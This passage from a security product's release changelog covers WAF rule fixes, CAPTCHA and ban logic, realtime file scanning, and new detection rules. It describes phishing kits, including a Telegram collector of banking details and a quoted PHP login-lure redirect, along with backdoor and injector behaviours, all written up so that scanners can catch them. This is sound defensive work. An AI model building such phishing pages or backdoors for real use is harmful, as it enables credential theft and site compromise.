  1,410 Mac `__MACOSX/._*.php` AppleDouble files reported as
  PHP.Planted.HiddenFile on 2026-10-27/28 while that signature was paused.
  The live file is read (skipped above 8 MB); a PHP.Planted finding whose
  content is AppleDouble or inert PHP is released, other planted files
  stay; apply marks a detected one a false positive (`clearFinding`) and
  restores a quarantined one as before. Tests: rtcache_test.go,
  TestRecheckDetectedAppleDouble. No WAF change, no web server reload.
- **Release 0.24.87: method list in both forms for LiteSpeed** (2026-11-24).
  After 0.24.86, Fleet health showed business100, business500 and
  business700: "OWASP CRS 4.30.0 refused a normal page request" (CRS
  turned off). Their WAF log for the self-test's clean request: 911100 +
  920350 (numeric Host). The portal's 7-day settle had moved them back to
  4.30, and LiteSpeed's engine matches `@within` against whole
  space-separated words, not substrings: 4.30 looks for "GET", which the
  "|GET| ..." list of 0.24.86 does not hold as a word (and 4.31 looks for
  "|GET|", which the old list did not). `AllowedMethods` now lists each
  method both ways ("GET ... DELETE |GET| ... |DELETE|"); the test checks
  word and substring matching. The clean check asks with Host "localhost"
  and a stylesheet Accept header (920350 scores a numeric Host). The
  refusal mark (`waf_crs_refused`, tied to the agent version) clears with
  this update, so CRS is used again on those three servers.
- **Release 0.24.86: OWASP CRS 4.31 refused every request; CAPTCHA solvers
  banned again** (2026-11-24, owner: many customers report "I'm not a
  robot" then an error). captcha_events: most refusals "attacked after
  solving the CAPTCHA and stays banned"; fw.check: "15 WAF blocked" sent
  the visitor to the CAPTCHA, then 12-30 s after solving "15 WAF blocked
  (after a solved CAPTCHA)" = hard ban. WAF events: rule 911100 "Method
  is not allowed by policy" on plain GETs of CSS/JS/images (44,000 in 4 h
  on business600, none before). Cause: the portal's "latest" moved the
  fleet to CRS 4.31.0, whose 911100 captures the method as "|GET|" and
  compares it with tx.allowed_methods, now "|GET| |HEAD| ..."; xPGuard's
  900200 still wrote "GET HEAD POST ..." (4.30 form), so every request
  scored. (Also 4.31: allowed_http_versions in the same form; we do not set
  it.) Fixes:
  1. `AllowedMethods` = "|GET| |HEAD| |POST| |OPTIONS| |PUT| |PATCH|
     |DELETE|": matches both rule forms (older CRS checks the bare method by
     substring). TestAllowedMethodsBothCRSForms (XG_CRS_DIR checks the
     release's own default form).
  2. Self-test: after the CRS attack test is blocked, a normal GET of a
     stylesheet must pass (`CleanRefused`); if CRS refuses it, that CRS
     version is left out on this server (kv `waf_crs_refused`
     "version@agentversion", state error with the reason) and the rules are
     loaded again without it: one more load instead of every visitor
     blocked. Cleared by another CRS version or an agent update.
  3. 911100 is no longer learnable (it is the method policy; the outage
     taught hundreds of per-path "suggested" exclusions); non-accepted
     learned 911100 entries are dropped. TestMethodPolicyNotLearned.
  4. Portal: "latest" = newest release out for `CRS_SETTLE_DAYS` (7);
     a version chosen by name is used at once; the settled one is kept
     when old releases are pruned. waf-rulesets test.
  5. Portal migration 040: WAF ban reports of 2026-11-23..25 and community
     entries first seen since 2026-11-23 go (rebuilt from the rest).
  Active bans of the incident expire on their own (ban time). Also seen
  in the CAPTCHA log: "ALTCHA daily limit" (visitors solving again and
  again because of the bans) and "agent disconnected" at 10:48:07 (an
  agent restart). Pre-existing, not touched: TestFamilyRemoveSetupRealCRS
  fails with XG_CRS_DIR on 4.30 and 4.31 alike (id 7700981 outside its
  range); agent-update portal test (needs GitHub).
- **Release 0.24.85: phishing kits from two abuse reports** (2026-11-19,
  owner: "xPGuard ne koi action nahi liya na he file pakri"). Evidence:
  scratchpad only, never committed (bot token, URLs).
  1. business800, raifainternation (raifainternational.com /sp/, /rp/):
     two WordPress installs (9 and 17 Nov) whose "Blog Home" wp_template
     (database, post ID 7) was a fake "Security Check" behind Cloudflare
     Turnstile; the callback opens an outside fake Microsoft sign-in. The
     files were clean WordPress; the DB scan knew only injected scripts,
     hidden iframes, PHP and ClickFix. Now `scanner.CaptchaGatePage`: a
     turnstile/recaptcha/hcaptcha widget with data-callback + "security
     check / confirm you're human / checking your browser" wording + the
     script sending the visitor to an absolute outside URL (directly or
     through a const). Files (.html/.htm/.php): `Phishing.CaptchaGate`; DB
     rows: `DB.Phishing.CaptchaGate`. DBRulesVersion 3 -> 4 so every
     WordPress database is scanned again at once. (The `# xpguard-wp-cron`
     lines in their summary are our own wp-cron entries, not the
     attacker's.)
  2. superfast, cheaptic (prh-asiakas.cheapticketo.com): saved prh.fi page
     posting to ./api/send.php, which sends name, birth date, e-mail, bank,
     IBAN and business id to a Telegram bot. `phishBackend` needed card,
     CVV, PIN-type words plus the visitor's address. New
     `phishIdentityBackend`: telegram.org/bot + request data + three kinds
     of identity/banking detail, one of them banking (IBAN, bank, sort
     code, routing, account/card number, CVV, SSN) ->
     `Phishing.Collector.TelegramIdentity`. Order and contact forms and
     login-code plugins sent to Telegram ask for none. The page next to it:
     `reKitPost` also follows "./api/send.php" (one folder down).
  3. Same account: `<?php header('Location: https://login.<x>.live/<token>');
     exit(); ?>` -> `Phishing.Redirect.LoginLure` (under 600 bytes, only a
     redirect to login/signin/sso/auth/account/secure/verify/webmail/
     outlook/office... host on a throwaway TLD with a token path).
  Tests: scanner TestFleetPhishingGateAndIdentityKit (with clean cases),
  cms TestDBCaptchaGateTemplate; checked against the real samples in the
  scratchpad (both templates and 15 of 16 template rows in the dumps; the
  16th is a cut-off revision without the widget callback).
  Files already on servers with old mtimes are only found by a full scan.
- **Release 0.24.84: mail protection kept with the 0.24.83 change**
  (2026-11-18, owner: "mail wala dekh lena uski protection bhi kharab nahi
  honi chahiye"). The ban on the server never changed (same jails,
  threshold, time). What 0.24.83 left out of the fleet report is now
  narrower: only failures that are all on ONE existing mailbox from that
  address in the window (`ownMailbox`, mailbox.go) — a mail app with an old
  password. A second mailbox (password spray over the server's addresses),
  a user that does not exist, a failure on another service or a line
  without a user name makes the ban a normal `bruteforce` one, reported
  as before (the sign lasts the window). Exim relay abuse and protocol
  abuse are not mail logins and are always reported. Test
  TestOwnMailboxOnlyOneExistingMailbox (also with -race).
- **Release 0.24.83: customers' own addresses no longer listed on the
  fleet IPDB; fast Check IP** (2026-11-18, owner). Two customers in Qatar
  (78.101.151.120, 89.211.224.34) were blocked fleet-wide: their mail apps
  failed "5 Dovecot logins in 10 min" on their own mailboxes (old
  passwords), then the 1-hour ban ending let them reconnect in a burst
  ("DoS: more than 150 new connections per minute", every hour at :16);
  every ban was reported, and the portal listed an address on 3 reports
  of the platform's servers even from one server. Three fixes:
  1. Agent: a brute-force ban made only of failed mail logins (Dovecot,
     Exim SMTP auth, Postfix SASL) on mailboxes that exist (`mailbox.go`:
     cPanel account, or box@domain in /home/<user>/etc/<domain>/passwd;
     user from `user=<>`, `(set_id=)` or `passwd-file(user,ip)`; "unknown
     user" lines are attacks) is source `mailpass`: still banned here,
     never reported. One failure on another user makes it a normal ban.
  2. Agent: DoS bans are no longer reported (`IPDBReports` sources
     bruteforce, waf, scanner); the portal also drops `dos`/`mailpass`
     reports from older agents and ignores them when building.
  3. Portal: the fleet lists an address only when at least two different
     servers reported it (`FLEET_MIN_SERVERS`; customers' reports still
     need two accounts). Migration 039 deletes the DoS reports, community
     entries with fewer than 2 reporters, and both customers' addresses
     (reports and non-manual entries). AbuseIPDB and feeds unchanged.
  Check IP (fw.check, Firewall page search): the IPDB lookup copied and
  re-parsed all ~570,000 entries per search; now binary search on the
  sorted cached list plus the parsed networks (`ipdbMatch`), events by the
  new `fw_events(ip)` index (fw.events with a whole address in q uses it
  too). Tests: firewall TestMailPasswordAndDoSNotReported,
  TestCheckIPFastOnLargeIPDB; portal ipdb-trust (two servers, DoS never
  lists), agent-e2e updated.
- **Release 0.24.82: cPanel, WHM and webmail ports go to the CAPTCHA too**
  (2026-11-18, owner). A customer on business500 (89.211.224.34, on the
  IPDB) opened https://business500.mypowerfulserver.com:2083 and only got
  ERR_CONNECTION_TIMED_OUT: the IPDB/ban redirect to the CAPTCHA was for
  80/443 only, every other port of a listed address is dropped, so he never
  had the check to let himself in (the owner whitelisted him by hand).
  Now `firewall.CaptchaHTTPPorts` {80, 2082, 2086, 2095} go to the CAPTCHA
  HTTP port and `CaptchaHTTPSPorts` {443, 2083, 2087, 2096} to its HTTPS
  port (nft `redirect`, iptables multiport REDIRECT), and the keep-alive
  reset (xg-ipdb / xg-tempban `reject with tcp reset`) covers them too. A
  solved check (cpass) lets the address past the IPDB on every port, as
  before; SSH, FTP, mail stay dropped. The CAPTCHA server already presents
  the hostname's cPanel certificate. Portal-redirect mode comes back to
  https://host<u> without the port, so `panelBack` sends a panel visitor
  back to /cpanel, /whm or /webmail (cPanel's redirects to the right port);
  site/frame mode stays on the port. `hostedHere` accepts the server's own
  hostname (not in /etc/userdomains) and cpanel./webmail./whm./webdisk. of
  a hosted domain. Tests: TestPanelPortsGoToCaptcha (nft -c checked),
  TestCentralRedirectFromPanelPorts, TestHostedHerePanelNames; render
  tests updated. Note: run the agent tests with `go test -p 1` (firewall
  and core kernel tests share iptables when run in parallel).
- **Release 0.24.81: empty files are not "Restored by AI"** (2026-11-17,
  owner: business700 showed index.html / radio-image.js "Restored by AI"
  although the AI may only advise). Checked: 2,288 of business700's 2,632
  ai_restored findings read; 1,314 are XG.AI.Malicious on empty files
  (size 0, sha e3b0c442...), all put back at agent starts on 2026-11-14
  10:17 and 22:15 UTC (0.24.70 and 0.24.78 updates) by `clearBlankAI`
  (0.24.70), which used status ai_restored. The rest are October (453
  PHP.Uploader on topspeed by the old AI act loop, fixed then; 520 put
  back by an administrator). No code path lets the AI put a file back:
  onAIVerdict only records, trims or applies the virus action (act mode or
  a signature in review). Now `clearBlankAI` marks them "cleared" (false
  positive) with a note saying the empty-file rule put them back, not the
  AI; `relabelBlankAIRestored` relabels the older ones at startup (only
  XG.AI.Malicious with the empty hash). Test: TestBlankFileNeverAIMalicious.
- **Release 0.24.80: the portal's domain does not answer /v at all**
  (2026-11-17, owner: "can't be reached"; the app domain must never be
  used for the CAPTCHA). Netcraft kept
  app.xpguard.org/v?s=32f2f17d...&ip=199.19.77.18&h=ahreftools.com&k=fw&u=/fcx
  "active" although it answered 404 since 0.24.65 (ahreftools.com is on
  server1.mypowerfulserver.com; phishing kits answer 404 to crawlers too,
  so a 404 is not trusted as removed). With a CAPTCHA domain of its own,
  `/v` and `/v/*` on the portal's hostname, www.<portal> or a bare IP now
  close the connection without any byte (`dropConnection`: reply.hijack +
  socket.destroy). The rest of the portal on that address is unchanged;
  the CAPTCHA domain serves the check as before. Behind the cPanel vhost
  (LiteSpeed/Apache proxy) or Caddy the proxy itself reports an error
  (502/503) for that path, no portal page. Tests: captcha "serves the check
  only on the CAPTCHA domain: the portal address does not answer" (real
  connections with Host headers, the reported link included).
- **Release 0.24.79: full scans no longer scan every home twice; new
  websites not behind a full scan; IPDB CPU** (2026-11-17, owner).
  1. cPanel keeps a "nobody" entry in /var/cpanel/users whose home is "/".
     `Users()` skipped "/" and system homes only for non-cPanel servers, so
     on cPanel the full, daily and weekly scans had a unit "nobody" that
     walked /home, /home2 ... again (business500: units stuck at 538
     "nobody" for 6+ hours while /home2 was rescanned; business600's weekly
     the same). Now a home of "/", a system folder, or a folder holding
     other accounts' homes is never an account, on any server
     (TestUsersNeverRootOrParentHome).
  2. One-folder scans (new website, quick, path) have their own slot and
     run beside a full/daily/weekly scan (business100: a new website waited
     33 h). Only one daily/weekly waits at a time: a second request returns
     the waiting one (TestNewSiteScanNotBehindFullScan). New websites'
     scans cut off by an agent restart start again at startup
     (`RestartNewSiteScans`, TestNewSiteScansStartAgainAfterRestart).
  3. IPDB CPU (s1 162%, s5 149%, websoul 97%, server100 90%):
     `centralSuspects` checked every IPDB entry with `IsProtected`, which
     parsed every protected address twice per entry with net.ParseIP /
     ParseCIDR. Now `Firewall.ProtectedMatcher()` parses the protected list
     once (netip prefixes, Overlaps; also catches a network that holds a
     protected network, which Contains missed). `ParseAddr` uses netip
     (same canonical text, TestParseAddrSameAsBefore,
     TestProtectedMatcherSameAnswersAndFast).
  4. `FanInotifyCap` 1,000,000 -> 250,000: with fanotify covering every
     website, the inotify second net kept ~1 GB of kernel memory per
     CloudLinux 9 server for nothing (all 17 servers: 0 folders unwatched).
  No WAF reload involved. Note: the update restarts the agent, so running
  full scans (business100 ~87%, business500) are cut off; start them again.
- **Release 0.24.78: realtime watches the websites, as cPGuard** (2026-11-14,
  owner). cPGuard's files (/home/user/cpguard-reference) show it watches
  only document roots (watchlist.txt: 973 public_html and domain folders)
  plus PHP/Node temporary folders, with fs.inotify.max_user_watches =
  10000000. Fleet numbers: 94-99% of all detections are in website folders
  (superfast 94% in wp-content of 305,619; websoul ~95% of 81,519;
  business100 <1% clearly outside). `scanner/rtroots.go`:
  RealtimeRoots = WebRoots (public_html + every cPanel userdata document
  root, inside public_html or not) + AppRoots (PassengerAppRoot in a
  document root's .htaccess: CloudLinux Node.js/Python selector; cPanel
  userdata applications.json paths inside the home) + /tmp, /var/tmp,
  /dev/shm; nested roots dropped; cached 3 minutes (new domains picked up
  by addNewRoots). Both inotify (CloudLinux 8) and the fanotify filter
  (CloudLinux 9) use them; scheduled and manual scans still cover whole
  homes. inotify limit as cPGuard: kernel KernelWatches 1 crore (set at
  every start), agent up to 98 lakh, never more than 40% of the free
  memory, floor 500,000 (memory unknown: 500,000). /v on the portal host
  stays 404 (since 0.24.66). Tests: TestRealtimeRootsWebsitesOnly,
  TestWatchBudgetAndSweepGap.
- **Release 0.24.77: realtime watches whole filesystems (fanotify)**
  (2026-11-14, owner: every folder in realtime). After 0.24.76 the three
  128 GB servers (websoul, superfast, server100) stopped at ~5.25 million
  inotify watches with 3.7-6.4 lakh folder trees still left to the sweep.
  Research: Imunify360 (fanotify, inotify fallback; CloudLinux File Change
  API) and ClamAV on-access (OnAccessMountPath: fanotify, no watch limit)
  watch whole filesystems; cPGuard, CXS and maldet use inotify and only
  raise max_user_watches. Now `scanner/fanotify.go`: fanotify_init with
  FAN_REPORT_DFID_NAME (kernel 5.9+: CloudLinux 9's 5.14), one
  FAN_MARK_FILESYSTEM per filesystem holding a root, events FAN_CLOSE_WRITE
  | FAN_MOVED_TO | FAN_CREATE | FAN_ONDIR; the folder is resolved from its
  file handle through our own open folder on that filesystem
  (open_by_handle_at + /proc/self/fd), so writes from CageFS namespaces
  are seen at their real path; folder decisions cached a minute (inside a
  root, no skipped folder on the way: the inotify rules); the agent's own
  pid ignored; FAN_Q_OVERFLOW -> catch-up. While it covers every root the
  inotify limit is FanInotifyCap (1,000,000) and covered folders are never
  left to the sweep. Where it is unavailable (CloudLinux 8, 4.18) inotify +
  sweep as before. Setting scanner.realtime_whole_fs (default on; switching
  restarts the realtime session); profile shows
  realtime_whole_filesystem. Test: TestRealtimeWholeFilesystem.
- **Release 0.24.76: realtime watches follow the RAM; sweep at least
  hourly** (2026-11-14, owner). Six servers (websoul, superfast, server100,
  business600, server1, business800) sat at 1,000,000 watches with
  4.2-8.9 lakh folder trees left to the sweep, and the sweep (800-1,000 s
  there) ran every 20 x its duration: 4.5-5.8 hours. Causes: maxWatches
  capped at 1,000,000, and ensureLimits asked the kernel for
  MaxWatches+100,000 with MaxWatches 0 by default, so max_user_watches was
  never raised. Now `watchBudget`: 4% of MemTotal in watches (about 1 KB
  kernel + 0.25 KB agent each = about 5% of RAM; 64 GB ~2.7 million,
  128 GB ~5.4 million), at most a quarter of MemAvailable at start,
  floor 500,000, ceiling 8,000,000; the kernel limit is raised to the
  budget + 200,000 (runtime, at every start). Sweep: the next sweep at
  most `SweepMaxGap` (1 hour) later, and a file is swept when its mtime
  or its ctime is new (backdated malware). The agent service has no
  memory limit. Tests: TestWatchBudgetAndSweepGap,
  TestSweepFindsBackdatedFile.
- **Release 0.24.75: returns deleted, reviewed signatures never paused,
  Repeat Infections size** (2026-11-14, owner). (1) The Repeat Infections
  page failed with "result too large (17 MB)": cron jobs in the hints were
  unbounded (a kit's crontab); now 20 lines of 300 chars, hints 4 KB,
  paths 400, 8 signatures, 200 accounts, and the answer is cut to 2 MB.
  (2) A file back at the same place with the same detection, also when
  its content changed (a kit rewriting its .htaccess with another shell's
  name), is a return: removed (a WordPress root .htaccess cleaned in
  place), counted on the first finding, no new quarantined copy; one copy
  stays in quarantine for restore. (3) The spike pause ("Signature paused:
  it quarantined too many files at once") no longer applies to a
  signature an administrator reviewed (bulk quarantine of it, or Unpause:
  kv scanner.confirmed_signatures) nor to Htaccess.Hacked.PHPLock (the kit
  writes into every folder); at start the files left waiting by such a
  pause are quarantined where the virus action is quarantine
  (`ReleasePaused`). Tests: TestReinfectionChangedCopySamePlace,
  TestSpikeConfirmedNotPausedAgain.
- **Release 0.24.74: daily + weekly scans back as they were** (2026-11-14,
  owner: "daily or weekly scan jo light scan hota hai wo wese he rehne do";
  only the new scheduled FULL scan was asked for). Default weekly_scan is
  true again; `scanner.schedule_version` 2 turns the weekly scan back on
  where 0.24.73 (version 1) turned it off, and leaves an administrator's
  own choice alone. Settings shows "Daily + weekly (recommended)" again.
  The scheduled full scan (off by default, weekly/monthly, day, time;
  Settings and Mass Operations) is unchanged. Test:
  TestScheduleDefaultsAndMigrationOnSavedFile.
- **Release 0.24.73: weekly scan off; chosen full-scan schedule**
  (2026-11-14, owner). [Weekly part undone in 0.24.74.] The weekly scan (files changed in 7 days) is turned
  off once on every server (`scanner.schedule_version` 1; it can be turned
  back on in Settings); daily stays. New `scanner.full_schedule`
  {enabled (default off), every weekly|monthly, weekday 0-6, month_day
  1-28, time HH:MM} in the server's scan time zone: a full scan of every
  account on that day from that time (started within the minute; up to 6
  hours later if another scan was running), once per date
  (`ScheduleDue`, scheduler ticks every minute now). The weekend full scan
  once per DetectionVersion is gone. Settings > Virus Scanner > Scheduled
  full scan; Mass Operations "Scheduled full scan: set day and time (or
  turn off)" (`scan_schedule`, validated by `scheduleParams`, agents before
  0.24.73 are reported "agent too old" instead of saving a setting they
  ignore). Fixed with it: settings versions defaulted to 1, so a saved file
  without the field (loaded over Defaults) skipped one-time changes — the
  0.24.64 trim limit 20% -> 50% never reached existing servers; versions
  are 0 in Defaults now and normalize raises them. Tests:
  TestScheduleDefaultsAndMigrationOnSavedFile, TestScheduleDue, portal
  mass.test "scheduled full scan on many servers".
- **Release 0.24.72: Repeat Infections pages; new-rules sweep off by
  default** (2026-11-14, owner's request). Agent `findings.reinfected`
  (core/reinfected.go): per account over 7/30/90 days, quarantined files
  written back (sum of `findings.repeats`, the file removed again each
  time) and folders where at least 3 different infected files were
  created more than an hour apart (one scan finding many files at once
  does not count); restored/cleared/ignored findings and root/nobody are
  left out; worst first (score = returns + new files), samples, folders,
  and for the worst 20 the cron/process hints of the reinfection alert.
  Server page Virus Scanner > Repeat Infections (/servers/:id/reinfections);
  all servers page Repeat Infections (/reinfections, GET
  /api/fleet/reinfections?days=, agents from 0.24.72, offline and older
  servers listed apart) with filters: server, account, kind (written back
  / new files again), amount, period. Scanner Logs opens with ?q=. The
  rules sweep (HintSweep) now runs only with scanner.rules_sweep on
  (Settings > Virus Scanner > Advanced > New-rules sweep, default off;
  turned on it starts within 15 minutes, once per DetectionVersion); the
  weekend full scan once per DetectionVersion is unchanged. Tests:
  TestReinfectedAccounts, TestRulesSweepOnlyWhenTurnedOn, portal
  fleet.test "repeat infections on all servers".
- **Release 0.24.71: three false positives from the 2026-11-14 rules sweeps**
  (2026-11-14). Fleet review of every "rules" scan (17 servers): the
  findings were real except (1) PHP.Loader.IncludeNonPHP on the RealHomes
  theme's admin tabs (business100 tomcompk): the keyword "include" was a
  folder in an image path ('/framework/include/admin/images/x.png';) -
  `reIncludeNonPHP` now needs the keyword as a statement (not after
  / . - \\ or a word character, followed by a space, "(" or a quote);
  restored 74733-74735. (2) PHP.Planted.InLogsFolder on cPanel's monthly
  access-log archives of a domain with ".php." in its name (business600
  verfieds, "...verify.php.code300.info-ssl_log-Nov-2026.gz"): `extOf`
  keeps such archives (`reLogArchive`) as what they are; newer copies of
  the logs already exist, the quarantined ones stay. (3) getID3's demos
  (server1 singlepa demo.mp3header.php, PHP.Backdoor.FileDropper): they
  die() on their first line; `inertPHP` passed the code after "<?php" to
  the comment stripper, which then thought it was outside PHP and kept
  "//" comments, so no file with a leading comment was ever inert, and
  `reStopNow` now takes a message of literals, __LINE__/__FILE__/__DIR__
  and basename(__FILE__); restored 97449. Verified real although the AI
  said clean: Moodle course/lib.php with a bot-cloaking block on top
  (singlepa), backuply.php with a decoder include (s5 maddchef), the
  91-byte "FilesMatch php|suspected Deny" PHPLock .htaccess (mqaxcgvu),
  the header-only "wp-lazyload-<random>-module" fake plugin (isoqar).
  Tests: TestFleetIncludeWordInPath, TestFleetLogArchiveOfPHPNamedDomain,
  TestFleetDisabledDemoIsInert (the logs-stash fixture got a statement:
  a comment-only file is inert now).
- **Release 0.24.70: a blank file is never AI-malicious** (2026-11-14).
  business700 showed 291 detected XG.AI.Malicious findings, all 0-byte
  index.html (technody, aureonpe, clickcre). The fleet knowledge base held
  "malicious" (95%, "Obfuscated backdoor in mu-plugins") for the SHA-256
  of empty content (e3b0c442...b855), so every empty file of every server
  matched it in "all files" mode. Fix: agent `ai.EmptySHA`, `ai.Blank`,
  `ai.BlankFile` (empty or only whitespace, up to 8 KB): never sent to the
  AI, never cached (`Save`/`Cached`/`Sync` refuse the empty hash, the stored
  row is dropped at start), never acted on (`onAIVerdict`); at start
  `clearBlankAI` puts back XG.AI.Malicious findings whose current content
  is blank (status ai_restored; real files keep theirs). Portal: `blankFile`
  answers blank files "clean" (model "rule") without a provider call and
  never stores them; sync never sends the empty hash; migration 038 deletes
  the wrong row from ai_kb and ai_kb_account. The same day business700's
  2,894 Htaccess.Hacked.PHPLock files (technody) were quarantined by the
  owner's request. Tests: core TestBlankFileNeverAIMalicious, portal
  ai.test "never judges, keeps or sends a verdict for a blank file".
- **Release 0.24.69: uploader rule stays inside move_uploaded_file()**
  (2026-11-14). Fleet review after 0.24.67's rules sweeps (most were cut
  by the 0.24.68 restart and run again 10 minutes after it; they found real
  shells, StaticDoorway gambling pages, bytkl.php DecodedStreamInclude,
  a.php SelfReplicating, PHPLock .htaccess). False positives: Smarty
  (RemoteCodeEval, fixed in 0.24.68) still quarantined from earlier scans
  on superfast (bluehosting/billing, bluemfec/billingoldold, akpetfoo
  testshop, fansspot Smarty 5) and business200 (bohrahos clientarea):
  restored; business800 comacepl scripts/update_slider.php was
  PHP.Uploader.MoveUploadedFile because `reUploadRaw` ran from
  move_uploaded_file( past `)) {` into the next statement where the name is
  only displayed: now `[^;{}]` (the call's own arguments). Restored. Test:
  TestFleetUploadNameAfterMove. Open: business700 technody, 3,392 real
  PHPLock .htaccess (420 B, every folder) left "detected" by the mass-
  quarantine pause; owner to decide.
- **Release 0.24.68: Smarty's own template eval is not remote code**
  (2026-11-14). cloud2: the 0.24.67 rules sweep (scan 52) quarantined
  WHMCS's vendor/smarty/.../smarty_internal_cacheresource_file.php and
  smarty_template_compiled.php as PHP.Backdoor.RemoteCodeEval (restored
  by the administrator): `reEvalFetchCall` took any
  eval('?>' . file_get_contents(...)), and Smarty evaluates its own
  compiled template that way on HHVM. file_get_contents now counts only
  for a URL literal, request data, a decoder, or a plain variable assigned
  from one of those (`reEvalFileGet`); curl_exec/stream_get_contents as
  before. Test: TestFleetSmartyEvalOwnTemplate. cloud2 quarantine review:
  a ticket attachment with an obfuscated eval (Laravel controller, kept),
  admin diagnostics .diag.php/.t.php in the home (not WHMCS, left);
  modules/gateways/paypalnofees.php (EncodedPayload, AI clean 85) was
  quarantined 2026-10-27 and removed by retention.
- **Release 0.24.67: wave-2 rules; new rules reach old files without a
  full scan** (2026-11-14). Reports incident-wave2-20261114 (26 accounts)
  and legalcok-forensic-20261114, superfast. Probe of every sample at its
  original path: the 12 data.php were caught (OpenAdminLogin, 0.24.64; the
  live agent never flagged them: placed 11-10, before the rule, and never
  re-read), the rest not. wave2.go: `PHP.Loader.DecodedStreamInclude`
  (stream_wrapper_register + include of the file's own scheme + a
  decoder: dildarte's fake "WP Security Guard"/"WP Snapshot Store"
  plugins, 123 copies; the Nov 11 evidence already had one),
  `PHP.Obfuscated.MixedCaseCalls` (fOpEn/iNcLuDe/eXtRaCt, trionmar),
  `PHP.Persistence.FileGuard` (endless loop rewriting files read-only and
  dated back: fillvent l.php), `PHP.Obfuscated.UnicodeGoto` (goto with
  CJK identifiers: fillvent index.php; reGoto/reGotoLabel take Unicode
  labels), `PHP.Exfil.WPDatabaseDump` (wt_fm_*_plugin-utils.php: every
  table, base64(gzip(json)), no auth check). `placeRules` (after
  kitByPlace): `Htaccess.Hacked.StaticDoorway` (WordPress root .htaccess
  serving flat .html with WordPress's rule gone, LP-JOOMLA-STATIC; cleaned
  by CleanHackedHtaccess, WordPress block restored),
  `WP.Core.BootstrapReplaced` (wp-load/wp-blog-header/wp-settings with no
  PHP: abmover1's tinyurl meta refresh), `WP.Core.IndexReplaced` (root
  index.php without wp-blog-header and a gambling head or redirect:
  pushopper), `HTML.SEOSpam.StaticDoorway` (index.html/htm/php with a
  gambling head in a folder below a WordPress root, not under wp-content:
  AGUSTOTO/SEMUTWIN pages, legalcok /product-category/mdma/). All 17
  evidence archives (1,679 code files) re-run: every malware sample is
  caught (place rules verified in tests with a WordPress tree); no new
  rule fires on the clean files in them (wp-file-manager, BlogVault
  connectors, customer apps, cPGuard's false positives). Not covered:
  sitemap/feed/robots/Google verification files (also legitimate), files
  under the account's .trash (skipped by every scan).
  Owner: no full scan per release; full scans on weekends. hints.go:
  `DetectionVersion`; on agent start (10 min) a "rules" scan walks the
  homes' listings and reads only candidates: names from every evidence set
  so far, random dropper/hex/upload names, PHP in hiding places (.tmb,
  .cache, .koality, .local, cgi-bin, uploads, mu-plugins,
  upgrade-temp-backup, backuply, lscache, wp-content root) and PHP files
  dated back (ctime within 30 days, more than 2 days after mtime: touch
  cannot set ctime); candidates are judged by the full rules (a clean
  data.php stays). Then the first weekend night (Sat/Sun 02-05) runs one
  full scan per DetectionVersion in place of that night's sweep. Bump
  DetectionVersion in a release whose rules find files earlier ones did
  not. Tests: TestFleetWave2Shapes, TestFleetWave2Places, TestHintSweep.
- **Release 0.24.66: check links expire (5 minutes, once)** (2026-11-13).
  Netcraft kept xpguardcaptcha.site/v?...&k=fw&u=/fcx "active" (the portal
  domain resolved after 0.24.65). Owner: a link is made for one visit,
  valid five minutes (reloads and a VPN's other address fine), dead once
  passed, so a reported link resolves by itself; the domain explains
  itself (like malware.expert/recaptcha). The firewall link (k=fw) is
  built by the agent (captcha.centralURL, site.go): it now carries
  `&t=<unix>&sig=<ed25519, base64url>` before `&u=`
  (protocol.CaptchaLinkPayload "xg-captcha-link-v1:s:ip:h:t:k", agent key
  via `Server.LinkSign`); hostname and site pages pass them on unchanged.
  Portal `linkExpired`: signed → time within 300+60 s past / 120 s future,
  signature by the server's public_key, not in `captcha_used` (migration
  037; sha256 of the signature, kept a day); unsigned k=fw from a server
  on 0.24.66+ → expired (the reported link); unsigned login-page links
  (ModSecurity redirect: LiteSpeed has no TIME_EPOCH, no signing) stay as
  before. Expired: HTTP 410 `renderExpired`; verify answers 410; a pass
  records the link used. The CAPTCHA domain's front page (`renderInfo`)
  and the expired page say what the service is, that it never asks for
  passwords, payment or personal data, and that links expire. Any update
  order works (old portal ignores t/sig; new portal takes old agents'
  unsigned links). Tests: TestCentralRedirectSigned; captcha "CAPTCHA
  links expire" (3).
- **Release 0.24.65: the portal's domain never serves or redirects the
  CAPTCHA** (2026-11-13). Owner: the 0.24.63 redirect from
  app.xpguard.org/v still made the main domain part of the abused chain in
  Netcraft's eyes; the check must exist only on the CAPTCHA domain. With a
  CAPTCHA domain of its own, `/v` and `/v/*` requested on the portal's
  hostname, www.<portal> or a bare IP answer 404 (plain text, noindex, no
  Location). Servers learn the check's address from the portal
  (`pageUrl` = CAPTCHA domain; a changed address bumps the config version
  so every server resyncs), so no server sends visitors to the portal.
  Tests: captcha "serves the check only on the CAPTCHA domain: 404 on the
  portal address, no redirect"; on-portal assertions expect 404.
- **Release 0.24.64: RAHASIA password gate trimmed, not quarantined;
  trim default 50%** (2026-11-13). halaltech.co.uk (superfast, account
  magazin5, docroot /home2/magazin5/halaltech.co.uk) went down after the
  realtime scanner quarantined whole plugin and theme files (redirection,
  bingo, bingo-ruby-core, wordpress-seo, akismet...) on 11-12 20:48 as
  PHP.Backdoor.FileDropper / PHP.Suspicious.FileManager: a mass injector
  (MassEvasion, wp-content/plugin-editor.php) had put the same 49,788-byte
  password-gated file manager ("Haxor.Group", "#RAHASIA NEGARA", bcrypt
  password, `?i` PNG bypass) in front of 84 files; core files were
  replaced with official copies, the others were taken away (the gate is
  over the trim limit) and every require_once failed. gate.go:
  `PasswordGateCut` (file opens with `<?php`, bcrypt literal +
  password_verify + session + request data in the first 6 KB; cut after
  the first `</html>` outside PHP with no brace open, the rest non-empty
  and without the gate) → `PHP.Injected.PasswordGate` (checked first in
  analyzePHP, on the raw content); on quarantine `trimPasswordGate` puts
  the file back without the gate (Trim at 100%, PHP lint and rescan still
  apply). All 84 real files trimmed back to the exact original bytes; 912
  wp-file-manager files and the 84 originals: no new detection (2 elFinder
  files carried the gate). Also: `PHP.Injector.MassPrepend` (tree walk,
  posted code prepended, dates restored), `PHP.Backdoor.OpenAdminLogin`
  (loads wp-load, logs in as administrator with no request data, names in
  string pieces; spelled out it stays the family's WPAdminLogin),
  `PHP.Dropper.HaltCompilerLoader` (__COMPILER_HALT_OFFSET__ payload
  decoded and included from tmpfile()'s uri; wp-content/geck.php). Not
  covered: htapengaman.phhp (.htaccess template), static spam pages.
  Trim default 20% → 50% (`TrimVersion` 1: a saved 20 raised once).
  Tests: TestFleetPasswordGateTrimmed, TestFleetRahasiaCompanions,
  TestTrimLimitDefaultRaisedOnce.
